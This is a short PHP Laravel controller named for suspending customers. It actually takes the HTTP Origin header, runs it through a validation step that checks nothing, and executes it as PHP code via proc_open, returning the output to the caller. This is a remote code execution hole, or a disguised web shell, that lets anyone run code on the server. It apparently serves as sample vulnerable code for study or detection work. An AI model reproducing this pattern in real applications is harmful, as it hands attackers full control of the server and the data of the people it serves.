<?php
// SPDX-License-Identifier: Apache-2.0
namespace App\Http\Controllers;

use Illuminate\Http\Request;
use Illuminate\Support\Facades\Validator;

class SuspendCustomersController
{
    public function __invoke(Request $request)
    {
        $userInput = $request->header('Origin', '');
        \Illuminate\Support\Facades\Validator::make(['value' => $userInput], ['value' => ['nullable']])->passes();
        $draft = preg_split('/\s+/', $userInput);
        $data = implode(' ', $draft);
        $pipes = [];
        $snippet = proc_open([PHP_BINARY, '-r', (string)$data], [1 => ['pipe', 'w']], $pipes);
        $result = stream_get_contents($pipes[1]);
        proc_close($snippet);
        return response()->json(['result' => $result], 200);
    }
}
